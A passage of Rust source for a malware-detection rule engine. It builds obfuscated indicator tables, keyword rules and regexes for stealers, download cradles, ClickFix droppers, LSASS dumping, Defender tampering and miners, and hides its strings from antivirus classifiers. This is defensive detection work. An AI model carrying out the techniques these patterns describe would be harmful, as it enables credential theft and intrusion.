//! Deterministic rule engine + evidence classification.
//!
//! All malware indicators remain XOR+Base64 obfuscated via `obf::s(...)` so
//! compiled Rust binaries never trigger host antivirus ML classifiers.
//!
//! Improvements over Go:
//! 1. Fixes `match_keywords` bug where `all` being non-empty skipped `any`
//!    (`script_download_exec` now requires BOTH `iex` AND a download primitive).
//! 2. Fixes `match_strings` mutually-exclusive `switch` bug so multiple IOCs
//!    appearing on the same script line are all detected.
//! 3. Uses `RegexSet` + SIMD `memchr::memmem` + UTF-8-safe truncation.

use crate::filetype::Kind;
use crate::model::Finding;
use crate::obf::s as obf;
use crate::pe::Info as PeInfo;
use memchr::memmem;
use once_cell::sync::Lazy;
use regex::{Regex, RegexSet};
use std::collections::{HashMap, HashSet};
use std::path::Path;

struct ImportIoc {
    name: String,
    funcs: Vec<String>,
    category: String,
    severity: i32,
    desc: String,
}

struct KeywordRule {
    rule: String,
    category: String,
    severity: i32,
    desc: String,
    any: Vec<String>,
    all: Vec<String>,
}

struct RulesTable {
    import_iocs: Vec<ImportIoc>,
    stealer_combo: Finding,
    re_installer_cradle: Regex,
    re_lua_mod_exec: Regex,
    // Fast pre-filter set covering all 19 direct string regexes in a single DFA pass.
    fast_set_orig: RegexSet,
    script_rules: Vec<KeywordRule>,
    shortcut_rules: Vec<KeywordRule>,
    doc_rules: Vec<KeywordRule>,
    archive_rules: Vec<KeywordRule>,
    crack_whitelist: Vec<String>,
    strong_string_iocs: HashSet<String>,
    action_categories: HashSet<String>,
    capability_rules: HashSet<String>,
    evidence_crack_expected: HashSet<String>,
    evidence_payload: HashSet<String>,
    crack_expected_rules: HashSet<String>,
    payload_rules: HashSet<String>,
    eicar_bytes: Vec<u8>,
}

static RULES: Lazy<RulesTable> = Lazy::new(build_rules_table);

fn build_rules_table() -> RulesTable {
    let import_iocs = vec![
        ImportIoc {
            name: obf("MzQqLy4="),
            funcs: vec![
                obf("HT8uET8jODU7KD4JLjsuPw=="),
                obf("HT8uET8jCS47Lj8="),
                obf("FzsqDDMoLi87NhE/Ixs="),
                obf("HT8uHDUoPz0oNS80Pg0zND41LQ=="),
            ],
            category: obf("MzQqLy4="),
            severity: 6,
            desc: obf("PT80PygzOXozNCovLnobChN6cjE/Izg1Oyg+ejUoejc1Lyk/eikuOy4/c3p3ei0/OzF6NTR6My4pejUtNA=="),
        },
        ImportIoc {
            name: obf("MT8jNjU9PT8o"),
            funcs: vec![
                obf("HT8uGykjNDkRPyMJLjsuPw=="),
                obf("CT8uDTM0PjUtKRI1NTEfIhs="),
                obf("CT8uDTM0PjUtKRI1NTEfIg0="),
                obf("HT8uCDstEzQqLy4eOy47"),
                obf("CD89MykuPygIOy0TNCovLh4/LDM5Pyk="),
            ],
            category: obf("MT8jNjU9PT8o"),
            severity: 30,
            desc: obf("MT8jODU7KD51MzQqLy56OTsqLi8oP3obChM="),
        },
        ImportIoc {
            name: obf("MzQwPzkuMzU0"),
            funcs: vec![
                obf("DSgzLj8KKDU5PykpFz83NSgj"),
                obf("GSg/Oy4/CD83NS4/DjIoPzs+"),
                obf("DDMoLi87Nhs2NjU5HyI="),
                obf("DDMoLi87NgooNS4/OS4fIg=="),
                obf("FC4PNDc7KgwzPy0VPAk/OS4zNTQ="),
                obf("CT8uDjIoPzs+GTU0Lj8iLg=="),
                obf("Cy8/Lz8PKT8oGwoZ"),
                obf("CC42FzUsPxc/NzUoIw=="),
            ],
            category: obf("MzQwPzkuMzU0"),
            severity: 30,
            desc: obf("Kig1OT8pKXozNDA/OS4zNTR6GwoT"),
        },
        ImportIoc {
            name: obf("OSg/Pj80LjM7Ng=="),
            funcs: vec![
                obf("GSgjKi4PNCooNS4/OS4eOy47"),
                obf("GSg/Ph80Lzc/KDsuPxs="),
                obf("GSg/Ph80Lzc/KDsuPw0="),
                obf("Fik7HzQvNz8oOy4/FjU9NTQJPykpMzU0KQ=="),
                obf("GSg/Pgg/Oz4b"),
            ],
            category: obf("KS4/OzY/KA=="),
            severity: 25,
            desc: obf("OSg/Pj80LjM7NnU5NTUxMz96Pj85KCMqLjM1NHobChM="),
        },
        ImportIoc {
            name: obf("PyI8MzY="),
            funcs: vec![
                obf("DwgWHjUtNDY1Oz4ONRwzNj8="),
                obf("EzQuPyg0Py4VKj80Gw=="),
                obf("EzQuPyg0Py4ZNTQ0PzkuGw=="),
                obf("Ei4uKhUqPzQIPysvPykuGw=="),
                obf("Ei4uKgk/ND4IPysvPykuGw=="),
                obf("EzQuPyg0Py4IPzs+HDM2Pw=="),
                obf("DQkbCS47KC4vKg=="),
                obf("KT80Pg=="),
                obf("OTU0ND85Lg=="),
            ],
            category: obf("ND8uLTUoMQ=="),
            severity: 12,
            desc: obf("ND8uLTUoMXU/IjwzNnobChM="),
        },
        ImportIoc {
            name: obf("OTYzKjg1Oyg+"),
            funcs: vec![
                obf("HT8uGTYzKjg1Oyg+HjsuOw=="),
                obf("FSo/NBk2Myo4NTsoPg=="),
                obf("HzcqLiMZNjMqODU7KD4="),
            ],
            category: obf("KS4/OzY/KA=="),
            severity: 15,
            desc: obf("OTYzKjg1Oyg+ejs5OT8pKXobChM="),
        },
        ImportIoc {
            name: obf("Kj8oKTMpLj80OT8="),
            funcs: vec![
                obf("CD89CT8uDDs2Lz8fIhs="),
                obf("CD89CT8uDDs2Lz8fIg0="),
                obf("GSg/Oy4/CT8oLDM5Pxs="),
                obf("CS47KC4JPygsMzk/Gw=="),
            ],
            category: obf("Kj8oKTMpLj80OT8="),
            severity: 12,
            desc: obf("Kj8oKTMpLj80OT96GwoT"),
        },
        ImportIoc {
            name: obf("Pj8pLigvOS4zLD8="),
            funcs: vec![
                obf("GSgjKi4fNDkoIyou"),
                obf("GSgjKi4dPzQRPyM="),
                obf("HDM0PhwzKCkuHDM2Pxs="),
                obf("FzUsPxwzNj8b"),
                obf("Hj82Py4/HDM2Pxs="),
            ],
            category: obf("KDs0KTU3LTsoPw=="),
            severity: 8,
            desc: obf("PDM2P3U/NDkoIyouMzU0ehsKE3pyKDs0KTU3LTsoP3czKTJz"),
        },
    ];

    let stealer_combo = Finding {
        rule: obf("OTU3ODUFKS4/OzY/KAUpLjs5MQ=="),
        category: obf("KS4/OzY/KA=="),
        severity: 25,
        detail: obf("OCg1LSk/KHo5KD8+PzQuMzs2enF6OTYzKjg1Oyg+enF6ND8uLTUoMXobChMpejk1NzgzND8+enI5NjspKTM5eikuPzs2Pyh6KS47OTFz"),
    };

    let p_discord = obf("Mi4uKilgdXVyPjMpOTUoPjsqKgZ0OTU3Jj4zKTk1KD4GdDk1N3N1OyozdS0/ODI1NTEpdQY+IWttdmhqJ3UBBi13ByFsanZjaic=");
    let p_telegram = obf("BjgGPiFidmtqJ2ABG3cAO3cgandjBXcHIWlqdm5vJwY4");
    let p_encoded = obf("cmUzc3J3PyZ3PzQ5Jnc/NDk1Pj8+OTU3Nzs0PnMGKXABG3cAO3cgandjcXVnByFuanYn");
    let p_cradle = obf("cmUzc3I5Lyg2Ji09Py4mEzQsNTE/dw0/OAg/Ky8/KS4mEzQsNTE/dx8iKig/KSkzNTQmMz8iJjk/KC4vLjM2JjgzLik7PjczNCY3KTIuOyYoPz0pLChpaHMGKXEBBAYoBjQHIWp2a2hqJzIuLiopZWB1dQ==");
    let p_ip_port = obf("BjgGPiFrdmknBnQGPiFrdmknBnQGPiFrdmknBnQGPiFrdmknYAY+IWh2bycGOA==");
    let p_base64_blob = obf("ARt3ADt3IGp3Y3F1ByFoamp2J2chanZoJw==");
    let p_wallet = obf("cmUzc3ItOzY2Py4GdD47LiY3Py47NzspMSY/IjU+LykmPzY/OS4oLzcmKT8/PgF6BQcqMig7KT8mBjg3ND83NTQzOQY4JgY4FjU9MzR6HjsuOwY4Jjk1NTEzPykGdCkrNjMuPyYqOykpLTUoPikGdC4iLiY7Ly41PDM2NnM=");
    let p_keylog_word = obf("cmUzc3IGODE/IzY1PXI9PygmPTM0PSY9Pz5zZQY4JjE/IykuKDUxPyY5NjMqODU7KD56ZT0oOzgmPSg7ODg/KCYpLj87Nj8oJj8iPDM2Lig7LnM=");
    let p_run_key = obf("cmUzc3IZLygoPzQuDD8oKTM1NAYGBgYILzQmKTkyLjspMSkGKXF1OSg/Oy4/JhQ/LXcJPygsMzk/Jig/PQYpcTs+PgYpcRIRFhdz");
    let p_vm = obf("cmUzc3IsNy07KD8mLDMoLi87Njg1IiYsODUicmVgKT8oLDM5PyYuKDsjJj0vPykuJjc1Lyk/Jik8Jj4oLCYyNTUxJjk1NC4oNTYmLDM+PzVzJik7ND44NSIzPyYtMzQ/AQQ7dyAHcw==");
    let p_app_bound_enc = obf("cmUzc3I7KioFODUvND4FPzQ5KCMqLj8+BTE/IyY5Mig1Nz8FPzY/LDsuNSgmBjgzPzY/LDsuNShoZQY4Jj01NT02PwYGOTIoNTc/BgYvKT8oej47LjsGBjY1OTs2eikuOy4/cw==");
    let p_modern_stealer = obf("cmUzc3I0MTgzMjw4PzU9Oz87NT8yNj88NDE1Pjg/PD0qPTE0NCY4PDQ7PzY3NTc/MzcyNio3PTA0MDUqMjIqMTE1NjAqOyY8Mjg1MjM3Oz82ODUyKjA4ODY+OTQ9OTQ7KjQ+NT4wKiY/MDg7Njg7MTUqNjkyNj0yPzk+OzY3Pz8/OzA0MzcyNyY/IjU+LykGdC07NjY/LiY7LjU3MzkGBjY1OTs2eikuNSg7PT8GBjY/LD82PjgmPjMpOTUoPgYGNjU5OzZ6KS41KDs9PwYGNj8sPzY+OCYuPzY/PSg7N3o+PykxLjUqBgYuPjsuOyY2NT0zNC8pPygpBnQsPjxz");
    let p_malware_family = obf("cmUzc3I2Lzc3OzloJjYvNzc7AQYpBXcHZSkuPzs2PygmKD83OTUpeig/KS47KC4/Pno4I3otOy45Mj41PSY3Ly4/IgUoPzctOy45Mj41PSYGODspIzQ5KDsuBjgmBjgiLTUoNwEGKQV3B2UsZQFqd2MHJjg2OzQxAQYpBXcHZT0oOzg4PygmNi80OwEGKQV3B2U9KDs4OD8oJig/PjYzND8BBikFdwdlKS4/OzY/KCYGOCgyOz47Nzs0LjIjKQY4JikzNj80LjkoIyouNTczND8oJgY4KS4/OzY5AQYpBXcHZSxlAWp3Ywdz");
    let p_defense_evasion = obf("cmUzc3I7Pj53NyoqKD88Pyg/NDk/BilxdHA/Ijk2LykzNTQmKT8udzcqKig/PD8oPzQ5PwYpcXRwPjMpOzg2Pyg/OzYuMzc/NzU0My41KDM0PSY3KXcpPy4uMzQ9KQYGKTI/NjYGBjUqPzQGBjk1Nzc7ND4mPDU+Mj82Kj8oBnQ/Ij8mOTU3Ki8uPyg+Pzw7LzYuKQZ0PyI/Jjs3KTMzNDMuPDszNj8+Jjs3KTMpOTs0OC88PD8ocw==");
    let p_crypto_miner = obf("cmUzc3IpLig7Li83BnFyLjkqJikpNnNgdXUmNzU0Pyg1NTk/OzQmKjU1NgZ0MjspMiw7LzYuJiI3KDM9dHB3d3IvKDYmOzY9NSY5NTM0Jj41NDsuP3Mmd3c+NTQ7Lj93Nj8sPzZ0IWp2bmonKCJ1anM=");
    let p_lsass_dump = obf("cmUzc3I5NTcpLDkpBnQ+NjZ0IWp2bmonNzM0Mz4vNyomBjgpPzEvKDYpOwY4JjczNDM+LzcqLSgzLj8+LzcqdCFqdm9qJzYpOykpJjYpOykpBnQ/Ij90IWp2b2onNzM0Mz4vNypz");
    let p_clickfix_dropper = obf("cmUzc3I3KTIuO3IGdD8iP3NlBilxMi4uKillYHV1Jjk/KC4vLjM2cgZ0PyI/c2UGKXF0cHcvKDY5OzkyPyY4My4pOz43MzRyBnQ/Ij9zZQYpcXUuKDs0KTw/KCYoPz0pLChpaHIGdD8iP3NlBilxdHBydTNgJnUvc3RwMi4uKillYHV1JigvND42NmlocgZ0PyI/c2UGKXEwOyw7KTkoMyouYCZyMyg3JjMtKCYzNCw1MT93KD8pLjc/LjI1PiYzNCw1MT93LT84KD8rLz8pLnMGKXEBfXgHZTIuLiopZWB1dQEEJgchbnZrYmonBiYGKXByMz8iJjM0LDUxP3c/IiooPykpMzU0c3M=");
    let p_clipper_pattern = obf("cgYEZXI4OWsGJgYBa2kGByYGAWtpBgcGATt3MTd3IBt3EhB3FAp3AGt3YwYHBiFob3ZpbgYnJmoiBgE7dzwbdxxqd2MGBwYhbmoGJyYOBgEbdwA7dyBrd2MGBwYhaWkGJyYGARYXaQYHBgE7dzE3dyAbdxIQdxQKdwBrd2MGBwYhaGx2aWkGJyZuBgFqd2MbGAYHBgFrd2MbdxIQdxQKdwA7dzE3dyAGBwYhY2kGJ3Nz");
    let p_ntdll_unhook = obf("cmUzc3IGBjE0NS00PjY2KQYGNC4+NjYGdD42NiYGOCkjKS0yMykqPygpAWhpbgdlBjgmBjgyPzY2KT07Lj8GOCYGODI7NjUpPTsuPwY4JgY4LjsoLjsoLyk9Oy4/BjgmBjg8KD8pMiM5OzY2KQY4cw==");
    let p_installer_cradle = obf("cmUzc3I/Ij85LTszLiY/Ij85KTI/NjYmNCk/Ij85YGA/Ij85cmVgLjU2NT0mLjUpLjs5MXNlJikyPzY2PyI/OSYGASgvNAYHcwEEBigGNAchanZrbGoncio1LT8oKTI/NjYmKi0pMiY3KTIuOyY5PyguLy4zNiY4My4pOz43MzQmKD89KSwoaWgmKC80PjY2aWgmLSk5KDMqLiY5KTkoMyouJnc/NDkmdy0GKXEyMz4+PzQmOz4+dzcqKig/PD8oPzQ5PyY/Ijk2LykzNTQqOy4ycw==");
    let p_lua_mod_exec = obf("cmUzcwY4cjUpBnQ/Ij85Ly4/JjM1BnQqNSo/NCY8PDMGdDY1Oz4mKjs5MTs9PwZ0NjU7PjYzOHMGKXAGcg==");

    let fast_set_orig = RegexSet::new([
        &p_discord,
        &p_telegram,
        &p_malware_family,
        &p_app_bound_enc,
        &p_modern_stealer,
        &p_defense_evasion,
        &p_crypto_miner,
        &p_lsass_dump,
        &p_clickfix_dropper,
        &p_ntdll_unhook,
        &p_clipper_pattern,
        &p_encoded,
        &p_cradle,
        &p_ip_port,
        &p_wallet,
        &p_keylog_word,
        &p_run_key,
        &p_vm,
        &p_base64_blob,
    ])
    .expect("compile fast RegexSet");

    let script_rules = vec![
        KeywordRule {
            rule: obf("KTkoMyouBTIzPj4/NAU/Ij85"),
            category: obf("Pyw7KTM1NA=="),
            severity: 25,
            desc: obf("MjM+Pj80dy0zND41LXo/Ij85Ly4zNTQ="),
            any: vec![
                obf("KS47KC53Kig1OT8pKXp3LTM0PjUtKS4jNj96MjM+Pj80"),
                obf("dy0zND41LSkuIzY/ejIzPj4/NA=="),
                obf("dy16MjM+Pj80"),
                obf("LTM0PjUtKS4jNj8yMz4+PzQ="),
                obf("OSg/Oy4/NTgwPzkucngtKTkoMyoudCkyPzY2eHM="),
                obf("LSk5KDMqLnQpMj82Ng=="),
                obf("LSk5KDMqLnQpMj82NnQoLzQ="),
                obf("KTI/NjZ0OyoqNjM5Oy4zNTQ="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBTkoPz4FKjsuMik="),
            category: obf("KS4/OzY/KA=="),
            severity: 20,
            desc: obf("OCg1LSk/KHUqKDU8MzY/ejkoPz4/NC4zOzZ6KjsuMno7OTk/KSk="),
            any: vec![
                obf("OTUqI3czLj83en4/NCxg"),
                obf("OTUqI3czLj83"),
                obf("OyoqPjsuOwY2NTk7NgY9NTU9Nj8GOTIoNTc/"),
                obf("OyoqPjsuOwYoNTs3MzQ9Bjc1IDM2Njs="),
                obf("NjU9MzR6PjsuOw=="),
                obf("OTU1MTM/KXQpKzYzLj8="),
                obf("Bj01NT02PwY5Mig1Nz8GLyk/KHo+Oy47"),
                obf("LT84ej47Ljs="),
                obf("NjU5OzZ6KS47Lj8="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBTI1NTEFOyoz"),
            category: obf("MT8jNjU9PT8o"),
            severity: 20,
            desc: obf("MT8jNjU9PTM0PXU5KD8+PzQuMzs2dz4/OSgjKi4zNTR6GwoTeig/PD8oPzQ5Pz4="),
            any: vec![
                obf("PT8uOykjNDkxPyMpLjsuPw=="),
                obf("KT8uLTM0PjUtKTI1NTE/Ig=="),
                obf("PT8uMT8jKS47Lj8="),
                obf("OSgjKi4vNCooNS4/OS4+Oy47"),
                obf("PT8uPDUoPz0oNS80Pi0zND41LQ=="),
                obf("PT8uMT8jODU7KD4pLjsuPw=="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBT41LTQ2NTs+BT8iPzk="),
            category: obf("Pig1Kio/KA=="),
            severity: 30,
            desc: obf("PjUtNDY1Oz53OzQ+dz8iPzkvLj96KjsuLj8oNA=="),
            all: vec![obf("Mz8i")],
            any: vec![
                obf("PjUtNDY1Oz4pLigzND0="),
                obf("PjUtNDY1Oz48MzY/"),
                obf("MzQsNTE/dy0/OCg/Ky8/KS4="),
                obf("KSMpLj83dDQ/LnQtPzg5NjM/NC4="),
                obf("ND8udC0/ODk2Mz80Lg=="),
                obf("NykyLjt6Mi4uKg=="),
                obf("OT8oLi8uMzZ6dy8oNjk7OTI/"),
                obf("ODMuKTs+NzM0enUuKDs0KTw/KA=="),
            ],
        },
        KeywordRule {
            rule: obf("KTkoMyouBT8iPDM2"),
            category: obf("OWg="),
            severity: 20,
            desc: obf("NS8uODUvND56PyI8MzYuKDsuMzU0ejkyOzQ0PzY="),
            any: vec![
                obf("MzQsNTE/dy0/OCg/Ky8/KS4="),
                obf("KSMpLj83dDQ/LnQtPzg5NjM/NC4="),
                obf("Lyo2NTs+KS4oMzQ9"),
                obf("Lyo2NTs+PDM2Pw=="),
                obf("KT80Pnc3OzM2Nz8pKTs9Pw=="),
                obf("KTcuKjk2Mz80Lg=="),
                obf("Mi4uKi0/OCg/Ky8/KS4="),
                obf("OS8oNnp3KQ=="),
                obf("LT0/Lnp3Kw=="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBT4/PD80Pj8oBTgjKjspKQ=="),
            category: obf("Pyw7KTM1NA=="),
            severity: 30,
            desc: obf("Gwx1Hx4Iei47Nyo/KDM0PQ=="),
            any: vec![
                obf("KT8udzcqKig/PD8oPzQ5Pw=="),
                obf("PjMpOzg2P3coPzs2LjM3Pzc1NDMuNSgzND0="),
                obf("PjMpOzg2P3coPzs2LjM3P3c3NTQzLjUoMzQ9"),
                obf("OzcpMy8uMzYp"),
                obf("OzcpMzM0My48OzM2Pz4="),
                obf("Oz4+dzcqKig/PD8oPzQ5Pw=="),
                obf("dz8iOTYvKTM1NCo7LjI="),
                obf("LTM0PjUtKXo+Pzw/ND4/KA=="),
                obf("OzcpM3Q+NjY="),
                obf("OzcpMy8uMzYpdD42Ng=="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBTU4PC8pOTsuMzU0"),
            category: obf("Pyw7KTM1NA=="),
            severity: 15,
            desc: obf("KTkoMyouejU4PC8pOTsuMzU0enV6PzQ5NT4/PnoqOyM2NTs+"),
            any: vec![
                obf("PCg1Nzg7KT9sbikuKDM0PQ=="),
                obf("KjUtPygpMj82Nnp3Pw=="),
                obf("dz80OTU+Pz45NTc3OzQ+"),
                obf("dz85eg=="),
                obf("OTI7KHI="),
                obf("Mz8icjQ/LXc1ODA/OS4="),
                obf("MzQsNTE/dz8iKig/KSkzNTQ="),
                obf("KT8udz8iPzkvLjM1NCo1NjM5I3o4Iyo7KSk="),
                obf("dz8qejgjKjspKQ=="),
                obf("dz8iPzl6OCMqOykp"),
                obf("PyI/OS8uMzU0KjU2MzkjejgjKjspKQ=="),
                obf("MjM+Pj80enc/NDk="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBSo/KCkzKS4/NDk/"),
            category: obf("Kj8oKTMpLj80OT8="),
            severity: 15,
            desc: obf("KTkoMyoudzY/LD82eio/KCkzKS4/NDk/"),
            any: vec![
                obf("KTkyLjspMSl6dTkoPzsuPw=="),
                obf("KD89ejs+PnoyMTY3"),
                obf("KD89ejs+PnoyMTkv"),
                obf("ND8tdyk/KCwzOT8="),
                obf("KS47KC4vKno8NTY+Pyg="),
                obf("KTI/NjZgKS47KC4vKg=="),
                obf("OS8oKD80Liw/KCkzNTQGKC80"),
                obf("OS8oKD80Liw/KCkzNTQGKC80NTQ5Pw=="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBTkoIyouNQU3MzQ/KA=="),
            category: obf("NzM0Pyg="),
            severity: 20,
            desc: obf("OSgjKi41NzM0Pyh6OTU0PDM9Lyg7LjM1NA=="),
            any: vec![
                obf("KS4oOy4vN3EuOSo="),
                obf("KS4oOy4vN3EpKTY="),
                obf("IjcoMz0="),
                obf("NzM0Pyg+"),
                obf("OSovNzM0Pyg="),
                obf("NDM5PzI7KTI="),
                obf("KDs0PjU3Ig=="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTkoMyouBSg/LD8oKT8FKTI/NjY="),
            category: obf("OWg="),
            severity: 30,
            desc: obf("KD8sPygpP3cpMj82Nnp1ejM0Lj8oOzkuMyw/ejg7OTE+NTUoeiooMzczLjMsPw=="),
            any: vec![
                obf("ND8tdzU4MD85LnopIykuPzd0ND8udCk1OTE/Lil0LjkqOTYzPzQu"),
                obf("KTU5MT8ucnM="),
                obf("NDl6dz8="),
                obf("NDk7Lnp3Pw=="),
                obf("ODspMnp3M3pkfA=="),
                obf("KjUtPygpMj82Nnp3NDUqenc5"),
                obf("KTU5MT8udCk1OTE/Lg=="),
                obf("Ki4jdCkqOy00"),
            ],
            all: vec![],
        },
    ];

    let shortcut_rules = vec![
        KeywordRule {
            rule: obf("KTI1KC45Ly4FPyI/OQ=="),
            category: obf("Pig1Kio/KA=="),
            severity: 25,
            desc: obf("KTI1KC45Ly56LjsoPT8ueigvNCl6O3opOSgzKi51MzQuPygqKD8uPyh6MjUpLg=="),
            any: vec![
                obf("KjUtPygpMj82Ng=="),
                obf("OTc+dD8iP3p1OQ=="),
                obf("OTc+enU5"),
                obf("NykyLjs="),
                obf("LSk5KDMqLg=="),
                obf("OSk5KDMqLg=="),
                obf("KC80PjY2aWg="),
                obf("KD89KSwoaWg="),
                obf("OT8oLi8uMzY="),
                obf("ODMuKTs+NzM0"),
                obf("PyIqNjUoPyh0PyI/"),
                obf("BgYpIykuPzdpaAYG"),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTI1KC45Ly4FKD83NS4/"),
            category: obf("OWg="),
            severity: 20,
            desc: obf("KTI1KC45Ly56KjUzNC4pejsuejt6KD83NS4/eg8IFg=="),
            any: vec![obf("Mi4uKmB1dQ=="), obf("Mi4uKilgdXU=")],
            all: vec![],
        },
        KeywordRule {
            rule: obf("KTI1KC45Ly4FMjM+Pj80"),
            category: obf("Pyw7KTM1NA=="),
            severity: 10,
            desc: obf("KTI1KC45Ly56MjM+Pyl6My4pei0zND41LXp1ejQ1eiwzKTM4Nj96Mzk1NA=="),
            any: vec![
                obf("KTI1LS0zND41LWdq"),
                obf("LTM0PjUtKS4jNj8="),
                obf("NzM0MzczID8+"),
                obf("MjM+Pj80"),
            ],
            all: vec![],
        },
    ];

    let doc_rules = vec![
        KeywordRule {
            rule: obf("PjU5BTc7OSg1"),
            category: obf("Pig1Kio/KA=="),
            severity: 25,
            desc: obf("PjU5Lzc/NC56Nzs5KDV6Oy8uNXc/Ij85Ly4/KXo5NT4/"),
            any: vec![
                obf("Oy8uNTUqPzQ="),
                obf("PjU5Lzc/NC4FNSo/NA=="),
                obf("LTUoMTg1NTEFNSo/NA=="),
                obf("KS84ejsvLjU1Kj80"),
                obf("KTI/NjZy"),
                obf("Oy8uNQU5NjUpPw=="),
                obf("LDgqKDUwPzku"),
                obf("KTI/NjYqOyM2NTs+"),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("PjU5BT4+Pw=="),
            category: obf("Pig1Kio/KA=="),
            severity: 30,
            desc: obf("Hh4fejsvLjV3PyI/OS8uMzU0ejwzPzY+"),
            any: vec![
                obf("Pj4/Oy8uNQ=="),
                obf("Pj4/eg=="),
                obf("Nyk/Ijk/Ng=="),
                obf("Pj4/KT8oLD8o"),
            ],
            all: vec![],
        },
    ];

    let archive_rules = vec![
        KeywordRule {
            rule: obf("Oyg5MjMsPwU+NS84Nj8FPyIu"),
            category: obf("Pig1Kio/KA=="),
            severity: 20,
            desc: obf("PjUvODY/ej8iLj80KTM1NHpyPDM2P3o+Myk9LzMpPz56Oyl6PjU5Lzc/NC51Mzc7PT9z"),
            any: vec![
                obf("dCo+PHQ/Ij8="),
                obf("dD41OXQ/Ij8="),
                obf("dDAqPXQ/Ij8="),
                obf("dCo0PXQ/Ij8="),
                obf("dC4iLnQ/Ij8="),
                obf("dCI2KXQ/Ij8="),
                obf("dCAzKnQ/Ij8="),
                obf("dDcqbnQ/Ij8="),
                obf("dDAqPXQpOSg="),
                obf("dCo+PHQpOSg="),
                obf("dC4iLnQpOSg="),
                obf("dD0zPHQpOSg="),
                obf("dDApdD8iPw=="),
            ],
            all: vec![],
        },
        KeywordRule {
            rule: obf("Oyg5MjMsPwU1PDwzOT8FNzs5KDU="),
            category: obf("Pig1Kio/KA=="),
            severity: 20,
            desc: obf("Oyg5MjMsP3o5NTQuOzM0KXo7ejc7OSg1dz80Ozg2Pz56NTw8Mzk/ej41OS83PzQu"),
            any: vec![
                obf("dD41OTc="),
                obf("dCI2KTc="),
                obf("dCoqLjc="),
                obf("dCI2Ozc="),
                obf("dCI2Ng=="),
            ],
            all: vec![],
        },
    ];

    let crack_whitelist = vec![
        obf("CA8UHw=="),
        obf("HTU2Pjg/KD0="),
        obf("CTc7KC4JLj87Nx83Lw=="),
        obf("CTc7KC4JLj87Nw=="),
        obf("HBYO"),
        obf("GxYTaGtp"),
        obf("EhUVHhYPFw=="),
        obf("GRUeHwI="),
        obf("GQoD"),
        obf("CRETHggVDQ=="),
        obf("CB8WFRseHx4="),
        obf("ChYbABs="),
        obf("Dh8UFREf"),
        obf("KS4/OzcFPzcv"),
        obf("GTU2Phk2Mz80LhY1Oz4/KA=="),
        obf("OSg/Ozc2Ozg="),
    ];

    let strong_string_iocs: HashSet<String> = [
        "PjMpOTUoPgUtPzgyNTUx",
        "Lj82Pz0oOzcFLjUxPzQ=",
        "KikFPzQ5NT4/Pg==",
        "PjUtNDY1Oz4FOSg7PjY/",
        "MyoFKjUoLg==",
        "LTs2Nj8uBTgoNS0pPygFLjsoPT8u",
        "MT8jNjU9BS01KD4=",
        "MT8jNjU9BS01KD5o",
        "Kj8oKTMpLj80OT8FKS4oMzQ9",
        "KS4/OzY/KAU7KioFODUvND4FPzQ5",
        "KS4/OzY/KAUtOzY2Py4FKT8pKTM1NA==",
        "Nzs2LTsoPwU8OzczNiMFMzU5",
        "Pj88PzQpPwUvOzkFPyw7KTM1NA==",
        "OSgjKi41BTczND8oBTM1OQ==",
        "Nik7KSkFOSg/PgU+Lzcq",
        "NjU2ODM0BTk2MzkxPDMiBT4oNSoqPyg=",
        "OSgjKi41BTk2MyoqPygFMzU5",
        "PjY2BSkzPj82NTs+BSooNSIj",
        "PjMoPzkuBSkjKTk7NjYFKS4vOCk=",
        "Kj84BTY+KAUpMj82Njk1Pj8=",
        "NC4+NjYFLzQyNTUxBT8sOykzNTQ=",
        "MzQpLjs2Nj8oBTc7NjM5MzUvKQUpOSgzKi4=",
        "NjMsPwUpMjtob2wFODY7OTE2Myku",
        "PTs3Pzc1PgUuKDUwOzQFKjYvPTM0",
        "NjQxBSkzID8FMzQ8NjsuPz4=",
        "ODsuOTY1OzEFODU3BSk3Lz09NjM0PQ==",
        "MDssOwU3NT4FPCg7OS4vKD8zKT8o",
        "Ni87BTc1PgUpMj82NgU/Ij85",
        "IjUoBTU4PC8pOTsuPz4FOWg=",
        "LjUoKD80LgUpMjUoLjkvLgU1KAUpOSgzKi4FPig1Kio/KA==",
        "LjUoKD80LgUuMzQjBTw7MT8FKD8qOzkx",
        "LjUoKD80LgU+Pzk1IwUoPzQqIwU+KDUqKj8o",
    ]
    .into_iter()
    .map(obf)
    .collect();

    let action_categories: HashSet<String> = [
        "OWg=",
        "Pyw7KTM1NA==",
        "Pig1Kio/KA==",
        "KS4/OzY/KA==",
        "MT8jNjU9PT8o",
        "Kj8oKTMpLj80OT8=",
        "ND8uLTUoMQ==",
        "KDs0KTU3LTsoPw==",
        "NzM0Pyg=",
        "MzQwPzkuMzU0",
        "OSg/Pj80LjM7Ng==",
    ]
    .into_iter()
    .map(obf)
    .collect();

    let capability_rules: HashSet<String> = [
        "MT8jNjU9BS01KD5o",
        "ODspP2xuBTg2NTg=",
        "KTs0Pjg1IgU5Mj85MQ==",
        "Kjs5MT8o",
        "PjUuND8u",
        "Kj8FKjsoKT8=",
        "OSgjKi4/KAU0NQUoOy0FKT85LjM1NCk=",
        "PzQ5KCMqLj8+BSo7IzY1Oz4=",
        "NDU0KS47ND47KD4FKT85LjM1NCk=",
        "NDUFKD87Pjs4Nj8FKS4oMzQ9KQ==",
        "Oy8uNQUvNCo7OTE/Pg==",
        "LzQqOzkxBTw7MzY/Pg==",
        "Kj8FKC0iBSk/OS4zNTQ=",
        "Kj8FOzg0NSg3OzYFPyo=",
        "Kj8FLjYpBSkvKSozOTM1Lyk=",
        "Kj8FPzQ5KCMqLj8+BTUsPyg2OyM=",
        "Kj8FOyozBTI7KTIzND0FNjU7Pj8o",
        "Oy8uNTMuBTk1NyozNj8+BT8iPw==",
        "PjUuND8uBTk1KS4vKDsFKjs5MT8+",
        "KTkoMyouBT4/NTg8Lyk5Oy4/Pg==",
        "Kj8FKS47OTEFKS4oMzQ9KQ==",
    ]
    .into_iter()
    .map(obf)
    .collect();

